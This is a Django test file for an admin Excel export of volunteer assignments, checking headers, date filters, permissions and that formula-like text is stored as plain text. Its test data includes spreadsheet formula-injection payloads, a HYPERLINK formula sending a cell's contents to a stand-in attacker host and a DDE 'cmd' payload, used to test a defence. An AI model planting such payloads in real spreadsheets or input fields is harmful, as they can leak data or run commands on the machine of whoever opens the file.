from datetime import timedelta
from io import BytesIO

from django.contrib.auth.models import User
from django.test import TestCase
from django.utils import timezone

from openpyxl import load_workbook
from rest_framework.test import APIClient

from accounts.models import UserProfile
from courses.models import Course, Subject
from teachers.models import Teacher

from .models import DailySchoolStatus, VolunteerAssignment


class Admin2ExcelExportTests(TestCase):

    def setUp(self):
        self.client = APIClient()

        self.course = Course.objects.create(
            name="Science"
        )

        self.subject = Subject.objects.create(
            name="Mathematics"
        )

        self.admin2_user = User.objects.create_user(
            username="excel_admin2",
            email="excel_admin2@example.com",
            password="AdminPassword123",
        )

        UserProfile.objects.create(
            user=self.admin2_user,
            role="ADMIN2",
            is_active=True,
        )

        self.volunteer_user = User.objects.create_user(
            username="excel_volunteer",
            email="excel_volunteer@example.com",
            password="VolunteerPassword123",
        )

        UserProfile.objects.create(
            user=self.volunteer_user,
            role="TEACHER_VOLUNTEER",
            is_active=True,
        )

        self.volunteer = Teacher.objects.create(
            auth_user=self.volunteer_user,
            user_id="EXCM001",
            name="Excel Volunteer",
            course=self.course,
            joining_year=2026,
            subject=self.subject,
            email="excel_volunteer@example.com",
            whatsapp_number="9876543210",
            free_days=[
                "Monday",
                "Tuesday",
                "Wednesday",
                "Thursday",
                "Friday",
                "Saturday",
            ],
            password="",
        )

        DailySchoolStatus.objects.create(
            date=timezone.localdate(),
            status="REGULAR_CLASS",
            created_by=self.admin2_user,
        )

        self.client.force_authenticate(
            user=self.admin2_user
        )

    # =========================================================
    # HELPERS
    # =========================================================

    def create_assignment(
        self,
        assignment_date=None,
        assigned_class="1",
        task="TEACHING",
        instruction="Teach mathematics.",
        email_status="SENT",
    ):
        if assignment_date is None:
            assignment_date = timezone.localdate()

        return VolunteerAssignment.objects.create(
            volunteer=self.volunteer,
            assignment_date=assignment_date,
            assigned_class=assigned_class,
            task=task,
            instruction=instruction,
            email_status=email_status,
            created_by=self.admin2_user,
        )

    def get_worksheet(self, response):
        workbook = load_workbook(
            filename=BytesIO(response.content)
        )

        return workbook.active

    def get_table_rows(self, worksheet):
        """
        Current production Excel layout:

        Row 1 -> Title
        Row 2 -> Date
        Row 3 -> Status / report information
        Row 4 -> additional report information
        Row 5 -> table headers
        Row 6+ -> assignment rows

        The production workbook freezes the sheet at A6.
        """

        rows = list(
            worksheet.iter_rows(
                values_only=True
            )
        )

        # Header row is row 5 (zero-based index 4).
        self.assertGreaterEqual(
            len(rows),
            5,
        )

        headers = rows[4]

        data_rows = [
            row
            for row in rows[5:]
            if any(
                value is not None
                for value in row
            )
        ]

        return headers, data_rows

    # =========================================================
    # BASIC EXPORT
    # =========================================================

    def test_admin2_can_export_excel(self):
        self.create_assignment()

        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        self.assertEqual(
            response.status_code,
            200,
        )

        self.assertEqual(
            response["Content-Type"],
            "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
        )

        self.assertIn(
            "attachment;",
            response["Content-Disposition"],
        )

        self.assertIn(
            ".xlsx",
            response["Content-Disposition"],
        )

    # =========================================================
    # VALID XLSX
    # =========================================================

    def test_exported_file_is_valid_xlsx(self):
        self.create_assignment()

        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        self.assertEqual(
            response.status_code,
            200,
        )

        workbook = load_workbook(
            filename=BytesIO(response.content)
        )

        self.assertGreaterEqual(
            len(workbook.sheetnames),
            1,
        )

        self.assertIsNotNone(
            workbook.active
        )

    # =========================================================
    # HEADERS
    # =========================================================

    def test_excel_contains_expected_headers(self):
        self.create_assignment()

        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        self.assertEqual(
            response.status_code,
            200,
        )

        worksheet = self.get_worksheet(
            response
        )

        headers, data_rows = self.get_table_rows(
            worksheet
        )

        expected_headers = [
            "Date",
            "Class",
            "Volunteer Name",
            "Volunteer ID",
            "Subject",
            "Role",
            "Instruction",
            "Volunteer Email",
            "Email Status",
            "Email Sent At",
        ]

        self.assertEqual(
            len(headers),
            len(expected_headers),
        )

        for header in expected_headers:
            self.assertIn(
                header,
                headers,
            )

        self.assertEqual(
            len(data_rows),
            1,
        )

    # =========================================================
    # ASSIGNMENT DATA
    # =========================================================

    def test_excel_contains_assignment_data(self):
        assignment = self.create_assignment(
            assigned_class="4",
            task="CHECKING",
            instruction="Check completed homework.",
        )

        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        self.assertEqual(
            response.status_code,
            200,
        )

        worksheet = self.get_worksheet(
            response
        )

        headers, data_rows = self.get_table_rows(
            worksheet
        )

        self.assertEqual(
            len(data_rows),
            1,
        )

        data_row = data_rows[0]

        date_index = headers.index("Date")
        class_index = headers.index("Class")
        name_index = headers.index("Volunteer Name")
        user_id_index = headers.index("Volunteer ID")
        subject_index = headers.index("Subject")
        role_index = headers.index("Role")
        instruction_index = headers.index("Instruction")
        email_index = headers.index("Volunteer Email")
        email_status_index = headers.index("Email Status")

        self.assertEqual(
            str(data_row[date_index]),
            str(assignment.assignment_date),
        )

        self.assertEqual(
            data_row[class_index],
            "Class 4",
        )

        self.assertEqual(
            data_row[name_index],
            "Excel Volunteer",
        )

        self.assertEqual(
            data_row[user_id_index],
            "EXCM001",
        )

        self.assertEqual(
            data_row[subject_index],
            "Mathematics",
        )

        self.assertEqual(
            data_row[role_index],
            "Checking",
        )

        self.assertEqual(
            data_row[instruction_index],
            "Check completed homework.",
        )

        self.assertEqual(
            data_row[email_index],
            "excel_volunteer@example.com",
        )

        self.assertEqual(
            data_row[email_status_index],
            "SENT",
        )

    # =========================================================
    # DATE FILTER
    # =========================================================

    def test_excel_export_accepts_date_filter(self):
        today = timezone.localdate()

        previous_date = (
            today - timedelta(days=2)
        )

        self.create_assignment(
            assignment_date=today,
            assigned_class="1",
            task="TEACHING",
        )

        self.create_assignment(
            assignment_date=previous_date,
            assigned_class="7",
            task="INVIGILATOR",
        )

        response = self.client.get(
            "/api/admin2/assignments/export-excel/",
            {
                "date": previous_date.isoformat(),
            },
        )

        self.assertEqual(
            response.status_code,
            200,
        )

        worksheet = self.get_worksheet(
            response
        )

        headers, data_rows = self.get_table_rows(
            worksheet
        )

        self.assertEqual(
            len(data_rows),
            1,
        )

        data_row = data_rows[0]

        date_index = headers.index("Date")
        class_index = headers.index("Class")
        role_index = headers.index("Role")
        name_index = headers.index("Volunteer Name")

        self.assertEqual(
            str(data_row[date_index]),
            str(previous_date),
        )

        self.assertEqual(
            data_row[class_index],
            "Class 7",
        )

        self.assertEqual(
            data_row[role_index],
            "Invigilator",
        )

        self.assertEqual(
            data_row[name_index],
            self.volunteer.name,
        )

    # =========================================================
    # EMPTY EXPORT
    # =========================================================

    def test_excel_export_handles_no_assignments(self):
        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        self.assertEqual(
            response.status_code,
            200,
        )

        worksheet = self.get_worksheet(
            response
        )

        rows = list(
            worksheet.iter_rows(
                values_only=True
            )
        )

        # Empty report still contains the report
        # header and table header.
        self.assertGreaterEqual(
            len(rows),
            5,
        )

        headers = rows[4]

        expected_headers = [
            "Date",
            "Class",
            "Volunteer Name",
            "Volunteer ID",
            "Subject",
            "Role",
            "Instruction",
            "Volunteer Email",
            "Email Status",
            "Email Sent At",
        ]

        for header in expected_headers:
            self.assertIn(
                header,
                headers,
            )

        data_rows = [
            row
            for row in rows[5:]
            if any(
                value is not None
                for value in row
            )
        ]

        self.assertEqual(
            len(data_rows),
            0,
        )

    # =========================================================
    # UNAUTHENTICATED
    # =========================================================

    def test_unauthenticated_user_cannot_export_excel(self):
        self.client.force_authenticate(
            user=None
        )

        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        self.assertEqual(
            response.status_code,
            401,
        )

    # =========================================================
    # ADMIN1 CANNOT EXPORT
    # =========================================================

    def test_admin1_cannot_export_excel(self):
        admin1_user = User.objects.create_user(
            username="excel_admin1",
            email="excel_admin1@example.com",
            password="AdminPassword123",
        )

        UserProfile.objects.create(
            user=admin1_user,
            role="ADMIN1",
            is_active=True,
        )

        self.client.force_authenticate(
            user=admin1_user
        )

        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        self.assertEqual(
            response.status_code,
            403,
        )

    # =========================================================
    # DATE FILTERING
    # =========================================================

    def test_excel_contains_only_selected_date_assignments(self):
        today = timezone.localdate()

        another_date = (
            today - timedelta(days=5)
        )

        self.create_assignment(
            assignment_date=today,
            assigned_class="1",
            task="TEACHING",
        )

        VolunteerAssignment.objects.create(
            volunteer=self.volunteer,
            assignment_date=another_date,
            assigned_class="9",
            task="CHECKING",
            instruction="Old assignment.",
            email_status="SENT",
            created_by=self.admin2_user,
        )

        response = self.client.get(
            "/api/admin2/assignments/export-excel/",
            {
                "date": today.isoformat(),
            },
        )

        self.assertEqual(
            response.status_code,
            200,
        )

        worksheet = self.get_worksheet(
            response
        )

        headers, data_rows = self.get_table_rows(
            worksheet
        )

        self.assertEqual(
            len(data_rows),
            1,
        )

        data_row = data_rows[0]

        date_index = headers.index("Date")
        class_index = headers.index("Class")

        self.assertEqual(
            str(data_row[date_index]),
            str(today),
        )

        self.assertEqual(
            data_row[class_index],
            "Class 1",
        )

    # =========================================================
    # FREEZE HEADER
    # =========================================================

    def test_excel_header_is_frozen(self):
        self.create_assignment()

        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        self.assertEqual(
            response.status_code,
            200,
        )

        worksheet = self.get_worksheet(
            response
        )

        self.assertEqual(
            worksheet.freeze_panes,
            "A6",
        )

    # =========================================================
    # TEXT CELLS / FORMULA PROTECTION (JAAGO-027)
    # =========================================================

    FORMULA_LIKE = [
        "=1+1",
        '=HYPERLINK("http://attacker.invalid/?x="&B1,"Click")',
        "+1",
        "-negative start",
        "@SUM(A1)",
        "\tTabbed text",
        "=",
        "-",
        "Normal instruction",
    ]

    def export_with_instructions(self, instructions):
        today = timezone.localdate()

        for offset, text in enumerate(instructions):
            self.create_assignment(
                assignment_date=today - timedelta(days=offset),
                instruction=text,
            )

        response = self.client.get(
            "/api/admin2/assignments/export-excel/?all=true"
        )

        self.assertEqual(response.status_code, 200)

        return self.get_worksheet(response)

    def data_cells(self, worksheet):
        return [
            cell
            for row in worksheet.iter_rows(min_row=6)
            for cell in row
            if cell.value is not None
        ]

    def test_formula_like_text_is_exported_exactly_as_entered(self):
        worksheet = self.export_with_instructions(self.FORMULA_LIKE)

        headers = [cell.value for cell in worksheet[5]]
        column = headers.index("Instruction") + 1

        exported = [
            worksheet.cell(row=row, column=column).value
            for row in range(6, 6 + len(self.FORMULA_LIKE))
        ]

        # Rows are exported in the view's own order; compare as sets of
        # exact strings so any added apostrophe or change is detected.
        self.assertCountEqual(exported, self.FORMULA_LIKE)

    def test_no_exported_cell_is_a_formula(self):
        worksheet = self.export_with_instructions(self.FORMULA_LIKE)

        cells = self.data_cells(worksheet)
        self.assertTrue(cells)

        formulas = [
            cell.coordinate
            for row in worksheet.iter_rows()
            for cell in row
            if cell.data_type == "f"
        ]

        self.assertEqual(formulas, [])

    def test_strings_are_stored_as_text_cells(self):
        worksheet = self.export_with_instructions(self.FORMULA_LIKE)

        string_cells = [
            cell
            for cell in self.data_cells(worksheet)
            if isinstance(cell.value, str)
        ]

        self.assertTrue(string_cells)

        for cell in string_cells:
            self.assertEqual(
                cell.data_type,
                "s",
                f"{cell.coordinate} is not a text cell",
            )

    def test_equals_prefixed_text_is_stored_as_text_not_formula(self):
        formula_text = '=HYPERLINK("http://attacker.invalid/?x="&B1,"Click")'

        worksheet = self.export_with_instructions([formula_text])

        headers = [cell.value for cell in worksheet[5]]
        cell = worksheet.cell(
            row=6,
            column=headers.index("Instruction") + 1,
        )

        self.assertEqual(cell.value, formula_text)
        self.assertEqual(cell.data_type, "s")
        self.assertNotEqual(cell.data_type, "f")

    def test_formula_like_volunteer_name_is_exported_as_text(self):
        self.volunteer.name = "=cmd|' /C calc'!A0"
        self.volunteer.save(update_fields=["name"])
        self.create_assignment()

        response = self.client.get(
            "/api/admin2/assignments/export-excel/"
        )

        worksheet = self.get_worksheet(response)
        headers = [cell.value for cell in worksheet[5]]
        cell = worksheet.cell(
            row=6,
            column=headers.index("Volunteer Name") + 1,
        )

        self.assertEqual(cell.value, "=cmd|' /C calc'!A0")
        self.assertEqual(cell.data_type, "s")

    def test_append_text_row_keeps_values_and_leaves_non_strings_alone(self):
        from datetime import date

        from openpyxl import Workbook

        from .views import append_text_row

        # (value, expected openpyxl data_type); None is not stored at all.
        cases = [
            ("=1+1", "s"),
            ("+1", "s"),
            ("-", "s"),
            ("-x", "s"),
            ("@x", "s"),
            ("\tx", "s"),
            ("\rx", "s"),
            ("plain", "s"),
            (5, "n"),
            (2.5, "n"),
            (None, "n"),
            (True, "b"),
            (date(2026, 12, 7), "d"),
        ]

        worksheet = Workbook().active

        append_text_row(worksheet, [value for value, _ in cases])

        for column, (original, expected_type) in enumerate(cases, start=1):
            cell = worksheet.cell(row=1, column=column)

            with self.subTest(column=column, value=original):
                # In-memory cell only (not a save/reload round trip).
                self.assertEqual(cell.value, original)
                self.assertEqual(cell.data_type, expected_type)

        self.assertNotIn(
            "f",
            [
                worksheet.cell(row=1, column=column).data_type
                for column in range(1, len(cases) + 1)
            ],
        )

    def test_carriage_return_text_is_a_text_cell_after_save_and_reload(self):
        # XML parsers normalise a literal carriage return to a line feed, and
        # openpyxl only keeps it if the XML writer escapes it. That is not
        # guaranteed, so this test checks what must hold either way: the cell
        # is text, is not a formula, and the text is unchanged apart from
        # CR/CRLF being read back as LF. The exact-CR case is not asserted.
        worksheet = self.export_with_instructions(["\rCarriage return text"])

        headers = [cell.value for cell in worksheet[5]]
        cell = worksheet.cell(
            row=6,
            column=headers.index("Instruction") + 1,
        )

        self.assertEqual(cell.data_type, "s")
        self.assertEqual(
            cell.value.replace("\r\n", "\n").replace("\r", "\n"),
            "\nCarriage return text",
        )

    def test_placeholder_dash_is_text_without_apostrophe(self):
        worksheet = self.export_with_instructions(["-"])

        headers = [cell.value for cell in worksheet[5]]
        cell = worksheet.cell(
            row=6,
            column=headers.index("Instruction") + 1,
        )

        self.assertEqual(cell.value, "-")
        self.assertEqual(cell.data_type, "s")
